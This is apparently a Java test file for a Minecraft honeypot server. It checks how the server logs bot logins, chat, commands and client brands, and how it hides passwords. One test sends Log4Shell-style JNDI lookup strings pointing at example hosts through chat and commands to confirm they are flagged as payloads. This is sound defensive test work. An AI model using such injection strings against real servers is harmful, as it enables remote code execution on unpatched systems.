package net.onelitefeather.lanius;

import net.kyori.adventure.text.Component;
import net.kyori.adventure.text.serializer.plain.PlainTextComponentSerializer;
import net.minestom.server.coordinate.Pos;
import net.minestom.server.entity.Player;
import net.minestom.server.event.EventDispatcher;
import net.minestom.server.event.player.PlayerBlockBreakEvent;
import net.minestom.server.event.player.PlayerChatEvent;
import net.minestom.server.instance.Instance;
import net.minestom.server.instance.block.Block;
import net.minestom.server.coordinate.BlockVec;
import net.minestom.server.network.packet.client.common.ClientPluginMessagePacket;
import net.minestom.server.network.packet.client.play.ClientChatMessagePacket;
import net.minestom.server.network.packet.server.play.SystemChatPacket;
import net.minestom.server.network.player.GameProfile;
import net.minestom.server.instance.block.BlockFace;
import net.minestom.testing.Collector;
import net.minestom.testing.Env;
import net.minestom.testing.EnvTest;
import net.minestom.testing.TestConnection;
import org.junit.jupiter.api.Test;

import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.BitSet;
import java.util.List;
import java.util.Map;
import java.util.UUID;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

@EnvTest
class HoneypotPlayerTest {

    private static final Pos SPAWN = new Pos(0, 64, 0);

    @Test
    void offlineLoginAdmitsAnyValidUsernameAndCountsTheLoginByCountry(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), geo("DE"));

        Player player = join(env, "Steve_01").player();

        assertTrue(player.isOnline());
        assertEquals(1L, fixture.counter("lanius.logins", "country", "DE"));
        assertTrue(fixture.records("login").isEmpty(),
                "the attempt is recorded at LoginStart, which the test client does not send; see HoneypotLoginTest");
    }

    @Test
    void loginBeyondThePlayerCapIsRefusedAndNotCountedAsALogin(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(1), GeoLookup.NONE);
        join(env, "First_01");

        Player second = join(env, "Second_01").player();

        assertFalse(second.isOnline());
        assertEquals(1L, fixture.counter("lanius.logins"));
    }

    @Test
    void idlePlayerIsDisconnectedAfterTheIdleTimeoutOnTheInjectedClock(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Player player = join(env, "Idle_01").player();

        fixture.clock.advance(Duration.ofSeconds(59));
        env.tick();
        assertTrue(player.isOnline(), "still online before the timeout");

        fixture.clock.advance(Duration.ofSeconds(1));
        env.tick();

        assertFalse(player.isOnline());
        assertEquals(60_000L, fixture.records("disconnect").get(0).getAttributes().get(Fields.DURATION_MS));
    }

    @Test
    void chatIsRecordedTruncatedTo256CharactersAndCancelled(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined talker = join(env, "Talker_01");
        PlayerChatEvent event = new PlayerChatEvent(talker.player(), List.of(), "x".repeat(1000));

        EventDispatcher.call(event);

        assertEquals(256, fixture.records("chat").get(0).getAttributes().get(Fields.TEXT).length());
        assertEquals(1L, fixture.counter("lanius.chat_messages"));
        assertTrue(event.isCancelled());
    }

    @Test
    void chatIsNotDeliveredToOtherPlayers(Env env) {
        new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined talker = join(env, "Talker_01");
        Joined listener = join(env, "Listener_01");
        Collector<SystemChatPacket> heard = listener.connection().trackIncoming(SystemChatPacket.class);

        chat(env, talker, "hello there");

        heard.assertEmpty();
    }

    @Test
    void loginPasswordIsNeverWrittenToAnyRecord(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined bot = join(env, "Bot_01");

        env.process().command().execute(bot.player(), "login hunter2");
        env.process().command().execute(bot.player(), "reg hunter2 hunter2");

        assertTrue(fixture.records().stream().noneMatch(r -> r.toString().contains("hunter2")));
        assertEquals("login", fixture.records("command").get(0).getAttributes().get(Fields.TEXT));
        assertEquals("reg", fixture.records("command").get(1).getAttributes().get(Fields.TEXT));
    }

    @Test
    void changePasswordAndLogoutArgumentsAreNeverWrittenToAnyRecord(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined bot = join(env, "Bot_05");

        env.process().command().execute(bot.player(), "changepassword hunter2 hunter3");
        env.process().command().execute(bot.player(), "logout hunter2");

        assertTrue(fixture.records().stream().noneMatch(r -> r.toString().contains("hunter")),
                "no AuthMe argument may reach a record");
        assertEquals("changepassword", fixture.records("command").get(0).getAttributes().get(Fields.TEXT));
    }

    @Test
    void knownCommandGetsItsFixedReply(Env env) {
        new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined bot = join(env, "Bot_02");
        Collector<SystemChatPacket> replies = bot.connection().trackIncoming(SystemChatPacket.class);

        env.process().command().execute(bot.player(), "plugins");

        assertEquals("Server Plugins (0):", plain(replies.collect().get(0).message()));
    }

    @Test
    void unlistedCommandGetsTheUnknownCommandReplyAndIsCountedAsOther(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined bot = join(env, "Bot_03");
        Collector<SystemChatPacket> replies = bot.connection().trackIncoming(SystemChatPacket.class);

        env.process().command().execute(bot.player(), "xploit-kit run");

        assertEquals("Unknown or incomplete command, see below for error", plain(replies.collect().get(0).message()));
        assertEquals(1L, fixture.counter("lanius.commands", "command", "other"));
    }

    @Test
    void clientBrandIsRecordedAndCountedUnderItsNormalizedName(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined modder = join(env, "Modder_01");

        brand(env, modder, "Fabri");

        assertEquals("Fabri", fixture.records("client_brand").get(0).getAttributes().get(Fields.CLIENT_BRAND));
        assertEquals(1L, fixture.counter("lanius.client_brands", "brand", "fabri"));
    }

    @Test
    void recordsOfOnePlayerAreOrderedAndShareOneIdentifier(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined player = join(env, "Timeline_01");

        brand(env, player, "vanilla");
        chat(env, player, "hello");
        env.process().command().execute(player.player(), "op steve");
        player.player().kick("bye");
        env.tick();

        List<String> events = fixture.records().stream()
                .map(r -> r.getAttributes().get(Fields.EVENT))
                .toList();
        // The login record belongs to the LoginStart, which Minestom's test client bypasses; see HoneypotLoginTest.
        assertEquals(List.of("client_brand", "chat", "command", "disconnect"), events);
        assertEquals(1L, fixture.records().stream()
                .map(r -> r.getAttributes().get(Fields.SESSION_ID)).distinct().count());
    }

    @Test
    void blockBreakInTheVoidWorldIsCancelled(Env env) {
        new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined builder = join(env, "Builder_01");
        var event = new PlayerBlockBreakEvent(builder.player(), builder.player().getInstance(),
                Block.STONE, Block.AIR, new BlockVec(0, 64, 0), BlockFace.TOP);

        EventDispatcher.call(event);

        assertTrue(event.isCancelled());
    }

    @Test
    void lookupStringInChatAndCommandsIsRecordedAsPayload(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);
        Joined bot = join(env, "Bot_04");

        chat(env, bot, "${jndi:ldap://chat.example/x}");
        env.process().command().execute(bot.player(), "say ${jndi:ldap://command.example/y}");

        List<String> sources = fixture.records("payload").stream()
                .map(r -> r.getAttributes().get(Fields.PAYLOAD_SOURCE))
                .toList();
        assertEquals(List.of("chat", "command"), sources);
        assertEquals(1L, fixture.counter("lanius.payloads", "source", "chat"));
        assertEquals(1L, fixture.counter("lanius.payloads", "source", "command"));
    }

    @Test
    void loginWithoutGeoDatabaseCountsUnknownCountry(Env env) {
        HoneypotFixture fixture = new HoneypotFixture(env, config(20), GeoLookup.NONE);

        join(env, "Plain_01");

        assertEquals(1L, fixture.counter("lanius.logins", "country", "unknown"));
    }

    private static Joined join(Env env, String name) {
        TestConnection connection = env.createConnection(new GameProfile(UUID.nameUUIDFromBytes(name.getBytes(StandardCharsets.UTF_8)), name));
        Instance instance = env.createEmptyInstance();
        return new Joined(connection, connection.connect(instance, SPAWN));
    }

    private static void chat(Env env, Joined sender, String message) {
        env.process().packetListener().processClientPacket(new ClientChatMessagePacket(
                message, 0L, 0L, null, 0, new BitSet(), (byte) 0), sender.player().getPlayerConnection());
    }

    private static void brand(Env env, Joined sender, String brand) {
        byte[] body = brand.getBytes(java.nio.charset.StandardCharsets.UTF_8);
        byte[] payload = new byte[body.length + 1];
        payload[0] = (byte) body.length;
        System.arraycopy(body, 0, payload, 1, body.length);
        env.process().packetListener().processClientPacket(
                new ClientPluginMessagePacket("minecraft:brand", payload), sender.player().getPlayerConnection());
    }

    private static GeoLookup geo(String country) {
        return address -> new Geo(country, null, null);
    }

    private static LaniusConfig config(int maxPlayers) {
        return LaniusConfig.from(Map.of("LANIUS_MAX_PLAYERS", Integer.toString(maxPlayers),
                "LANIUS_SIMULATION", "false"));
    }

    private static String plain(Component component) {
        return PlainTextComponentSerializer.plainText().serialize(component);
    }

    private record Joined(TestConnection connection, Player player) {
    }
}
